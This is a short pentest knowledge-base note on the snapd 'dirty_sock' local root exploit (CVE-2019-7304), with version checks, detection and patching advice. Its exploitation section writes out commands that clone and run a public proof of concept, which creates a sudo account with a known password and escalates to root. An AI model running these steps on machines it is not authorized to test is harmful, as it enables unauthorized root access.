# Snap (Dirty Sock)

**`dirty_sock` (CVE-2019-7304) is a flaw in `snapd`'s local REST API — exposed on a Unix socket to any local user — that let an unprivileged user create a new local administrator (sudo) account and escalate to root.** `snapd` is the daemon behind Ubuntu's snap packages and listens on `/run/snapd.socket`; an access-control bug in how it parsed the socket peer's UID allowed calling privileged API endpoints (installing a crafted snap that runs an install hook as root). It is a clean root on Ubuntu ≤ 2.37.1 and remains a useful check on older Ubuntu boxes.

## Detect a vulnerable target

```bash
snap version 2>/dev/null          # vulnerable: snapd < 2.37.1
ls -la /run/snapd.socket           # the local API socket
```

## Exploitation

Two public variants: one installs a crafted snap with a root install-hook, the other abuses the `create-user` API. The `dirty_sockv2` snap approach is the most reliable:

```bash
# untested - Chris Moberly / initstring PoC
git clone https://github.com/initstring/dirty_sock.git
cd dirty_sock
python3 dirty_sockv2.py        # installs a malicious snap -> creates user 'dirty_sock' (sudo)
su dirty_sock                  # password: dirty_sock
sudo su -                      # -> root
```

Version 1 (`dirty_sockv1`) uses the `create-user` endpoint against internet-connected hosts; v2 is offline and preferred.

## Detection and defenses

- **Detection:** new local accounts created via snapd, unexpected snap installs, access to `/run/snapd.socket` by unprivileged users.
- **Defenses:** **update snapd** (≥ 2.37.1); remove snapd if unused; monitor local account creation and snap install events.

## Related
- [Linux Privilege Escalation](README.md) — module MOC
- [D Bus Privilege Escalation](D-Bus-Privilege-Escalation.md) — another privileged-local-daemon channel
- [Linux User Details](Linux-User-Details.md) — spot newly created privileged users
- [Linux Hardening](Linux-Hardening.md) — patching and minimising local daemons
